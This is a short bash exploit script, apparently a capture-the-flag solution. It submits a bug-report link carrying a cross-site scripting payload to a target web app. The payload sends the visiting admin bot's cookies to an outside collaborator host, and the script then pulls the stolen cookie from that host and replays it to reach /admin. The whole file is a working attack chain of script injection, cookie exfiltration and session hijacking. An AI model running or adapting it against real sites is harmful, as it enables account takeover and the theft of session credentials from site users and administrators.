#!/usr/bin/env nix-shell
#! nix-shell -I nixpkgs=https://github.com/NixOS/nixpkgs/archive/c23193b943c6c689d70ee98ce3128239ed9e32d1.tar.gz -i bash -p bash -p curl -p websocat -p cacert
set -euo pipefail

nonce="$RANDOM-$RANDOM"

url="$1%2Fsearch-autocomplete%3Fquery%3D%253Cscripr%253Ewindow.locatin%3D%2522%2F%2Fcollaborator.m%2522%252b%2522e%2522%252b%2522m%2522%252b%2522e%2522%252b%2522s.n%2522%252b%2522z%2Fput%2F$nonce/%22%252bdocument.cooki%3C/scripr%3E"
curl -v -H 'content-type: application/x-www-form-urlencoded' -X POST --data-raw 'link='"$url" $1/report-a-bug

cookie="$(curl -m 10 -v https://collaborator.memes.nz/get/$nonce)"

curl -v -H "Cookie: $cookie" $1/admin
